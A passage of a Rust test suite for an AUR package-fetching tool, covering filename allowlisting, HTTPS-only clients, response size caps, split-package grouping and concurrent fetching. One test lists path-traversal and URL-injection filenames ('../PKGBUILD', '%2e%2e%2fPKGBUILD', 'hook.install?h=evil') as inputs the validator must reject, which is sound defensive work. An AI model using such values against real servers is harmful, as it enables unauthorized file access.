        assert!(dep_findings[1].message.contains("aur-test-runner"));
        assert!(dep_findings[1].message.contains("checkdepends"));
    }

    #[test]
    fn is_safe_cgit_filename_enforces_strict_allowlist_and_blocks_traversal_and_percent_encoding() {
        for valid in [
            "PKGBUILD",
            "my-pkg.install",
            "foo_bar+1.2.install",
            "tool99",
        ] {
            assert!(
                is_safe_cgit_filename(valid),
                "expected '{valid}' to be accepted"
            );
        }

        for invalid in [
            "",
            ".",
            "..",
            ".hidden.install",
            "../PKGBUILD",
            "foo..bar.install",
            "%2e%2e%2fPKGBUILD",
            "foo%20bar.install",
            "sub/file.install",
            "sub\\file.install",
            "hook.install?h=evil",
            "hook.install#frag",
            "pkg@host.install",
            "café.install",
        ] {
            assert!(
                !is_safe_cgit_filename(invalid),
                "expected '{invalid}' to be rejected"
            );
        }
    }

    #[tokio::test]
    async fn build_aur_client_rejects_plain_http_urls() {
        let client = build_aur_client().expect("client builds cleanly");
        let err = client
            .get("http://example.invalid/rpc/v5/info")
            .send()
            .await
            .expect_err("plain HTTP must be rejected by https_only(true)");
        assert!(
            err.is_builder(),
            "expected builder error for http scheme before any network I/O, got: {err:?}"
        );
    }

    #[test]
    fn cgit_response_cap_accepts_within_limit_and_rejects_oversized_bodies() {
        let url = "https://aur.archlinux.org/cgit/aur.git/plain/PKGBUILD?h=demo";

        assert!(check_declared_content_length(None, MAX_CGIT_RESPONSE_BYTES, url).is_ok());
        assert!(
            check_declared_content_length(
                Some(MAX_CGIT_RESPONSE_BYTES as u64),
                MAX_CGIT_RESPONSE_BYTES,
                url
            )
            .is_ok()
        );
        assert!(matches!(
            check_declared_content_length(
                Some(MAX_CGIT_RESPONSE_BYTES as u64 + 1),
                MAX_CGIT_RESPONSE_BYTES,
                url
            ),
            Err(AurError::ResponseTooLarge {
                limit: MAX_CGIT_RESPONSE_BYTES,
                ..
            })
        ));

        let limit = 16;
        let mut buf = Vec::new();
        push_capped_chunk(&mut buf, b"pkgname=", limit, url).expect("first chunk fits");
        push_capped_chunk(&mut buf, b"demo1234", limit, url).expect("exact limit fits");
        assert_eq!(buf.len(), limit);

        let err = push_capped_chunk(&mut buf, b"!", limit, url)
            .expect_err("exceeding cap by 1 byte must fail");
        assert!(matches!(err, AurError::ResponseTooLarge { limit: 16, .. }));
        assert_eq!(buf.len(), limit);
    }

    #[test]
    fn group_infos_by_package_base_merges_split_packages_and_skips_missing_entries() {
        let targets = vec![
            AurTarget {
                name: "suite-core".to_string(),
                installed_version: Some("1.0.0-1".to_string()),
            },
            AurTarget {
                name: "local-only".to_string(),
                installed_version: Some("0.1.0-1".to_string()),
            },
            AurTarget {
                name: "suite-daemon".to_string(),
                installed_version: Some("1.0.0-1".to_string()),
            },
            AurTarget {
                name: "solo-pkg".to_string(),
                installed_version: None,
            },
        ];

        let mut info_by_name = BTreeMap::new();
        for (name, base) in [
            ("suite-core", "suite"),
            ("suite-daemon", "suite"),
            ("solo-pkg", "solo-pkg"),
        ] {
            info_by_name.insert(
                name.to_string(),
                AurPackageInfo {
                    name: name.to_string(),
                    package_base: base.to_string(),
                    version: "1.0.0-1".to_string(),
                    ..Default::default()
                },
            );
        }

        let grouped = group_infos_by_package_base(&targets, &info_by_name);
        assert_eq!(grouped.len(), 2);
        let suite_names: Vec<&str> = grouped["suite"].iter().map(|i| i.name.as_str()).collect();
        assert_eq!(suite_names, vec!["suite-core", "suite-daemon"]);
        assert_eq!(grouped["solo-pkg"].len(), 1);
    }

    #[tokio::test]
    async fn fetch_package_base_files_deduplicates_pkgbuild_and_install_fetches() {
        use std::sync::Mutex;

        let shared_pkgbuild =
            "pkgbase=suite\npkgname=(suite-core suite-daemon)\ninstall=suite.install\n";
        let shared_members = [
            AurPackageInfo {
                name: "suite-core".to_string(),
                package_base: "suite".to_string(),
                version: "1.0.0-1".to_string(),
                ..Default::default()
            },
            AurPackageInfo {
                name: "suite-daemon".to_string(),
                package_base: "suite".to_string(),
                version: "1.0.0-1".to_string(),
                ..Default::default()
            },
        ];
        let shared_refs: Vec<&AurPackageInfo> = shared_members.iter().collect();

        let calls = Mutex::new(Vec::new());
        let calls_ref = &calls;
        let fetched =
            fetch_package_base_files_with("suite", &shared_refs, |base, filename| async move {
                calls_ref.lock().unwrap().push((base, filename.clone()));
                match filename.as_str() {
                    "PKGBUILD" => Ok(shared_pkgbuild.to_string()),
                    "suite.install" => Ok("post_install() { echo ok; }\n".to_string()),
                    other => Err(AurError::HttpStatus {
                        url: format!("https://aur.archlinux.org/{other}"),
                        status: 404,
                    }),
                }
            })
            .await
            .expect("shared split fetch should succeed");

        // Both split packages share PKGBUILD + suite.install -> 2 fetches total instead of 4.
        assert_eq!(
            *calls.lock().unwrap(),
            vec![
                ("suite".to_string(), "PKGBUILD".to_string()),
                ("suite".to_string(), "suite.install".to_string()),
            ]
        );
        assert_eq!(fetched.len(), 2);
        assert_eq!(
            fetched["suite-core"]
                .install_script
                .as_ref()
                .map(|s| s.filename.as_str()),
            Some("suite.install")
        );
        assert_eq!(
            fetched["suite-daemon"]
                .install_script
                .as_ref()
                .map(|s| s.filename.as_str()),
            Some("suite.install")
        );

        // Split packages with distinct package_<name>() install overrides still get their own script,
        // while PKGBUILD and a 404 generated install script are each fetched only once.
        let split_pkgbuild = r#"
pkgbase=suite
pkgname=(suite-core suite-daemon suite-docs suite-man)
install=missing.install

package_suite-core() {
    install=core.install
}

package_suite-daemon() {
    install="${pkgname}.install"
}
"#;
        let split_members = [
            AurPackageInfo {
                name: "suite-core".to_string(),
                package_base: "suite".to_string(),
                version: "1.0.0-1".to_string(),
                ..Default::default()
            },
            AurPackageInfo {
                name: "suite-daemon".to_string(),
                package_base: "suite".to_string(),
                version: "1.0.0-1".to_string(),
                ..Default::default()
            },
            AurPackageInfo {
                name: "suite-docs".to_string(),
                package_base: "suite".to_string(),
                version: "1.0.0-1".to_string(),
                ..Default::default()
            },
            AurPackageInfo {
                name: "suite-man".to_string(),
                package_base: "suite".to_string(),
                version: "1.0.0-1".to_string(),
                ..Default::default()
            },
        ];
        let split_refs: Vec<&AurPackageInfo> = split_members.iter().collect();

        let split_calls = Mutex::new(Vec::new());
        let split_calls_ref = &split_calls;
        let split_fetched =
            fetch_package_base_files_with("suite", &split_refs, |base, filename| async move {
                split_calls_ref
                    .lock()
                    .unwrap()
                    .push((base, filename.clone()));
                match filename.as_str() {
                    "PKGBUILD" => Ok(split_pkgbuild.to_string()),
                    "core.install" => Ok("post_install() { echo core; }\n".to_string()),
                    "suite-daemon.install" => Ok("post_install() { echo daemon; }\n".to_string()),
                    other => Err(AurError::HttpStatus {
                        url: format!("https://aur.archlinux.org/{other}"),
                        status: 404,
                    }),
                }
            })
            .await
            .expect("split fetch with overrides should succeed");

        assert_eq!(
            *split_calls.lock().unwrap(),
            vec![
                ("suite".to_string(), "PKGBUILD".to_string()),
                ("suite".to_string(), "core.install".to_string()),
                ("suite".to_string(), "suite-daemon.install".to_string()),
                ("suite".to_string(), "missing.install".to_string()),
            ]
        );
        assert_eq!(
            split_fetched["suite-core"]
                .install_script
                .as_ref()
                .map(|s| s.filename.as_str()),
            Some("core.install")
        );
        assert_eq!(
            split_fetched["suite-daemon"]
                .install_script
                .as_ref()
                .map(|s| s.filename.as_str()),
            Some("suite-daemon.install")
        );
        assert_eq!(split_fetched["suite-docs"].install_script, None);
        assert_eq!(split_fetched["suite-man"].install_script, None);
    }

    #[tokio::test]
    async fn fetch_package_bases_concurrent_bounds_in_flight_tasks_and_streams_progress() {
        use std::sync::atomic::{AtomicUsize, Ordering};

        let groups: Vec<(String, Vec<AurPackageInfo>)> = (0..10)
            .map(|i| {
                let name = format!("pkg-{i}");
                (
                    name.clone(),
                    vec![AurPackageInfo {
                        name: name.clone(),
                        package_base: name,
                        version: "1.0.0-1".to_string(),
                        ..Default::default()
                    }],
                )
            })
            .collect();

        let in_flight = Arc::new(AtomicUsize::new(0));
        let peak_in_flight = Arc::new(AtomicUsize::new(0));
        let in_flight_cb = Arc::clone(&in_flight);
        let peak_cb = Arc::clone(&peak_in_flight);

        let mut progress_events = Vec::new();
        let fetched = fetch_package_bases_concurrent_with(
            groups,
            3,
            move |base, filename| {
                let in_flight = Arc::clone(&in_flight_cb);
                let peak = Arc::clone(&peak_cb);
                async move {
                    let active = in_flight.fetch_add(1, Ordering::SeqCst) + 1;
                    peak.fetch_max(active, Ordering::SeqCst);
                    // Yield twice so sibling tasks actually overlap on the runtime without sleeping.
                    tokio::task::yield_now().await;
                    tokio::task::yield_now().await;
                    in_flight.fetch_sub(1, Ordering::SeqCst);

                    match filename.as_str() {
                        "PKGBUILD" => Ok(format!("pkgname={base}\npkgver=1.0.0\n")),
                        other => Err(AurError::HttpStatus {
                            url: format!("https://aur.archlinux.org/{other}"),
                            status: 404,
                        }),
                    }
                }
            },
            |ev| progress_events.push(ev),
        )
        .await
        .expect("concurrent base fetches should succeed");

        assert_eq!(fetched.len(), 10);
        assert_eq!(in_flight.load(Ordering::SeqCst), 0);
        let peak = peak_in_flight.load(Ordering::SeqCst);
        assert!(peak > 1, "expected concurrent execution, peak was {peak}");
        assert!(peak <= 3, "semaphore cap exceeded, peak was {peak}");

        assert_eq!(progress_events.len(), 10);
        assert!(progress_events.iter().all(|ev| ev.total == 10));
        let completed_seq: Vec<usize> = progress_events.iter().map(|ev| ev.completed).collect();
        assert_eq!(completed_seq, (1..=10).collect::<Vec<_>>());
    }
}
